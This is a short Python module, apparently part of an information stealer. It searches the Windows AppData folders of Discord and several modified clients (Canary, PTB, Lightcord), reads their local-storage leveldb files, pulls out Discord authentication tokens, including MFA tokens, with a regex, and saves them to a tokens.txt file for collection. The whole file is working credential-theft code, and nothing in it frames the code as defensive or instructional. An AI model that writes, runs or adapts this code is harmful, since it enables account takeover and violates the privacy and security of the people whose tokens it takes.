import os, re

TOKEN_RE = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")

def collect(out_dir: str):
    ddir = os.path.join(out_dir, "discord")
    os.makedirs(ddir, exist_ok=True)
    roots = [
        os.path.expandvars(r"%APPDATA%\discord"),
        os.path.expandvars(r"%APPDATA%\discordcanary"),
        os.path.expandvars(r"%APPDATA%\discordptb"),
        os.path.expandvars(r"%APPDATA%\Lightcord"),
    ]
    tokens = set()
    for root in roots:
        if not os.path.isdir(root):
            continue
        ldb = os.path.join(root, "Local Storage", "leveldb")
        if os.path.isdir(ldb):
            for fn in os.listdir(ldb):
                if fn.endswith((".log", ".ldb")):
                    p = os.path.join(ldb, fn)
                    try:
                        with open(p, "rb") as f:
                            data = f.read()
                        for m in TOKEN_RE.findall(data.decode("utf-8", "ignore")):
                            tokens.add(m)
                    except Exception:
                        pass
    with open(os.path.join(ddir, "tokens.txt"), "w", encoding="utf-8") as f:
        f.write("\n".join(sorted(tokens)))
